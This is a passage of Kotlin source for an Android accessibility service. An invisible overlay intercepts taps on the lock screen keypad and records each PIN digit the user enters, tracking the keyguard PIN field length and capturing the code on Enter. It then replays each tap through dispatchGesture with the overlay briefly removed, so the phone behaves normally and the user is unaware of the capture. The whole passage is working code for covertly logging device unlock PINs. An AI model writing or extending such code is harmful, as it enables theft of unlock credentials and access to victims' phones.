                MotionEvent.ACTION_UP -> {
                    touching = false
                    // A stray UP from the replayed gesture can land here after the
                    // window is re-added; without a DOWN it must not become a tap.
                    if (!hasDown) return true
                    hasDown = false
                    if (moved) {
                        val duration = (ev.eventTime - downAt).coerceIn(80L, 900L)
                        forwardSwipe(downX, downY, ev.rawX, ev.rawY, duration)
                    } else {
                        handleTap(downX.toInt(), downY.toInt())
                    }
                }
                MotionEvent.ACTION_CANCEL -> {
                    touching = false
                    moved = false
                    hasDown = false
                }
            }
            return true
        }

        /**
         * Resolves the live node under the point: a digit is appended only when the node
         * actually carries one (a tap on the clock background must not add a fake digit).
         */
        private fun handleTap(sx: Int, sy: Int) {
            Log.d(TAG, "handleTap $sx,$sy")
            val h = scanHandler
            if (h == null) {
                mainHandler.post { dispatchTap(sx, sy) }
                return
            }
            h.post {
                val svc = service
                val root = try { svc?.rootInActiveWindow } catch (_: Throwable) { null }
                if (root == null) {
                    mainHandler.post { dispatchTap(sx, sy) }
                    return@post
                }
                var target: AccessibilityNodeInfo? = null
                var digit: String? = null
                var enter = false
                var fieldLen = -1
                try {
                    val found = findTargetAt(root, sx, sy)
                    target = found?.node
                    digit  = found?.digit
                    enter  = found?.enter == true
                    if (digit != null) fieldLen = pinFieldLength(root)
                } finally {
                    try { root.recycle() } catch (_: Throwable) {}
                }
                val node = target
                val delete = node != null && isDeleteNode(node)
                val clicked = if (node != null) clickNodeOrAncestor(node, sx, sy) else clickNodeAt(sx, sy)
                try { node?.recycle() } catch (_: Throwable) {}

                val capturedDigit = digit
                val capturedEnter = enter
                val capturedLen   = fieldLen
                mainHandler.post {
                    if (!isScanning) return@post
                    if (capturedDigit == null && delete && capturedLen < 0 && pinDigits.isNotEmpty()) {
                        pinDigits.setLength(pinDigits.length - 1)
                    }
                    if (capturedDigit != null) {
                        syncBeforeAppend(capturedLen)
                        recordDigit(capturedDigit)
                    }
                    if (capturedEnter) flushPin("enter")
                }
                if (!clicked) mainHandler.post { dispatchTap(sx, sy) }
            }
        }

        private fun clickNodeOrAncestor(node: AccessibilityNodeInfo, sx: Int, sy: Int): Boolean {
            if (try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Throwable) { false }) {
                return true
            }
            var parent = try { node.parent } catch (_: Throwable) { null }
            var depth = 0
            while (parent != null && depth < 3) {
                var current = parent
                if (try { current.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Throwable) { false }) {
                    try { current.recycle() } catch (_: Throwable) {}
                    return true
                }
                val next = try { current.parent } catch (_: Throwable) { null }
                try { current.recycle() } catch (_: Throwable) {}
                parent = next
                depth++
            }
            return clickNodeAt(sx, sy)
        }

        private fun dispatchTap(x: Int, y: Int) {
            Log.d(TAG, "dispatchTap $x,$y")
            dispatchWithRemove(x.toFloat(), y.toFloat(), x.toFloat(), y.toFloat(), 60L)
        }

        private fun forwardSwipe(x1: Float, y1: Float, x2: Float, y2: Float, duration: Long) {
            Log.d(TAG, "forward swipe $x1,$y1 -> $x2,$y2 dur=$duration")
            mainHandler.post { dispatchWithRemove(x1, y1, x2, y2, duration) }
        }

        /** ACTION_CLICK on the deepest clickable node containing a dot. */
        private fun clickNodeAt(sx: Int, sy: Int): Boolean {
            val svc = service ?: return false
            val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null } ?: return false
            return try {
                val node = findClickableAtPoint(root, sx, sy)
                val ok = try { node?.performAction(AccessibilityNodeInfo.ACTION_CLICK) == true }
                         catch (_: Throwable) { false }
                try { node?.recycle() } catch (_: Throwable) {}
                ok
            } finally {
                try { root.recycle() } catch (_: Throwable) {}
            }
        }

        /**
         * Deepest visible node containing the point that is a digit or the Enter key.
         * Falls back to the node itself (so ancestors can be clicked) when neither matches.
         */
        private fun findTargetAt(
            node: AccessibilityNodeInfo,
            x: Int,
            y: Int,
            depth: Int = 0,
        ): Target? {
            if (depth > 12) return null
            val b = Rect()
            try {
                node.getBoundsInScreen(b)
                if (!node.isVisibleToUser || !b.contains(x, y)) return null
                var best: Target? = null
                for (i in 0 until node.childCount) {
                    val child = node.getChild(i) ?: continue
                    val deeper = findTargetAt(child, x, y, depth + 1)
                    if (deeper != null) {
                        if (best != null) try { best.node.recycle() } catch (_: Throwable) {}
                        best = deeper
                    }
                    try { child.recycle() } catch (_: Throwable) {}
                }
                if (best != null) return best
                val digit = singleDigit(node.text?.toString())
                    ?: singleDigit(node.contentDescription?.toString())
                val enter = isEnterNode(node)
                if (digit != null || enter) {
                    return Target(AccessibilityNodeInfo.obtain(node), digit, enter)
                }
                return Target(AccessibilityNodeInfo.obtain(node), null, false)
            } catch (_: Throwable) {
                return null
            }
        }

        private fun isDeleteNode(node: AccessibilityNodeInfo): Boolean {
            val id = node.viewIdResourceName.orEmpty().lowercase()
            if (id.endsWith(":id/delete_button") || id.endsWith(":id/key_delete") ||
                id.endsWith(":id/backspace") || id.contains("backspace")) return true
            val label = (node.text?.toString().orEmpty() + " " + node.contentDescription?.toString().orEmpty())
                .trim().lowercase()
            return label.contains("delete") || label.contains("apagar") || label.contains("excluir") ||
                label.contains("backspace") || label == "⌫"
        }

        private fun isEnterNode(node: AccessibilityNodeInfo): Boolean {
            val id = node.viewIdResourceName.orEmpty()
            if (ENTER_IDS.any { id == it }) return true
            if (id.endsWith(":id/key_enter") || id.endsWith(":id/enter") || id.endsWith(":id/key_ok")) return true
            val label = (node.text?.toString().orEmpty() + " " + node.contentDescription?.toString().orEmpty())
                .trim().lowercase()
            return label == "enter" || label == "ok" || label == "confirm" || label == "done" ||
                label == "enter pin" || label == "confirmar" || label == "ok."
        }

        /** Length of the visible keyguard PIN field, -1 when the app has no such field. */
        private fun pinFieldLength(root: AccessibilityNodeInfo): Int {
            for (id in PIN_FIELD_IDS) {
                val nodes = try { root.findAccessibilityNodeInfosByViewId(id) } catch (_: Throwable) { emptyList() }
                for (n in nodes) {
                    try {
                        if (n.isVisibleToUser && n.isEditable) return n.text?.length ?: 0
                    } finally { try { n.recycle() } catch (_: Throwable) {} }
                }
            }
            return findEditableLength(root, 0)
        }

        private fun findEditableLength(node: AccessibilityNodeInfo, depth: Int): Int {
            if (depth > 10) return -1
            try {
                if (node.isVisibleToUser && node.isEditable) return node.text?.length ?: 0
                for (i in 0 until node.childCount) {
                    val child = node.getChild(i) ?: continue
                    val len = findEditableLength(child, depth + 1)
                    try { child.recycle() } catch (_: Throwable) {}
                    if (len >= 0) return len
                }
            } catch (_: Throwable) {}
            return -1
        }

        private fun findClickableAtPoint(
            node: AccessibilityNodeInfo,
            x: Int,
            y: Int,
            depth: Int = 0,
        ): AccessibilityNodeInfo? {
            if (depth > 12) return null
            var best: AccessibilityNodeInfo? = null
            try {
                val b = Rect()
                node.getBoundsInScreen(b)
                if (node.isVisibleToUser && node.isClickable && b.contains(x, y)) {
                    best = AccessibilityNodeInfo.obtain(node)
                }
                for (i in 0 until node.childCount) {
                    val child = node.getChild(i) ?: continue
                    val deeper = findClickableAtPoint(child, x, y, depth + 1)
                    if (deeper != null) {
                        if (best != null && deeper !== best) {
                            try { best.recycle() } catch (_: Throwable) {}
                        }
                        best = deeper
                    }
                    try { child.recycle() } catch (_: Throwable) {}
                }
            } catch (_: Throwable) {}
            return best
        }

        /**
         * Remove window, dispatch gesture, then re-add window.
         * Mutating window flags mid-event causes InputDispatcher to drop the event —
         * a full removeView/addView cycle avoids that. Used for taps (zero-length path)
         * and swipe replays after an in-overlay drag.
         */
        private fun dispatchWithRemove(x1: Float, y1: Float, x2: Float, y2: Float, durationMs: Long) {
            Log.d(TAG, "dispatchRemove ${x1.toInt()},${y1.toInt()} dur=$durationMs forwarding=${forwarding.get()}")
            if (!forwarding.compareAndSet(false, true)) return
            touching = false
            hasDown = false
            val wm  = windowManager ?: run { forwarding.set(false); return }
            val svc = service       ?: run { forwarding.set(false); return }
            if (padView !== this) { forwarding.set(false); return }

            try { wm.removeView(this) } catch (_: Throwable) {}

            val restored = AtomicBoolean(false)
            val restore: () -> Unit = {
                if (restored.compareAndSet(false, true)) {
                    // The gesture callback fires when dispatch ends, not when the
                    // injected UP is delivered. Restoring before the tail lands here
                    // feeds the overlay its own gesture (phantom taps / feedback loop).
                    mainHandler.postDelayed({
                        if (padView === this@PadView && this@PadView.parent == null) {
                            try { wm.addView(this@PadView, params) } catch (_: Throwable) {}
                            readyAt = android.os.SystemClock.uptimeMillis() + RESTORE_GRACE_MS
                        }
                        forwarding.set(false)
                    }, durationMs + GESTURE_TAIL_MS)
                }
            }

            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) {
                restore(); return
            }
            val path = Path().apply {
                moveTo(x1, y1)
                if (x1 != x2 || y1 != y2) lineTo(x2, y2)
            }
            val stroke  = GestureDescription.StrokeDescription(path, 0, durationMs)
            val gesture = GestureDescription.Builder().addStroke(stroke).build()
            var dispatched = false
            try {
                dispatched = svc.dispatchGesture(
                    gesture,
                    object : AccessibilityService.GestureResultCallback() {
                        override fun onCompleted(g: GestureDescription?) { restore() }
                        override fun onCancelled(g: GestureDescription?) { restore() }
                    },
                    null
                )
            } catch (_: Throwable) {}
            if (!dispatched) restore()
            // Safety-net: callback never fired (OEM bug) — restore window anyway.
            mainHandler.postDelayed({ restore() }, GESTURE_SAFETY_MS + durationMs)
        }
    }
}
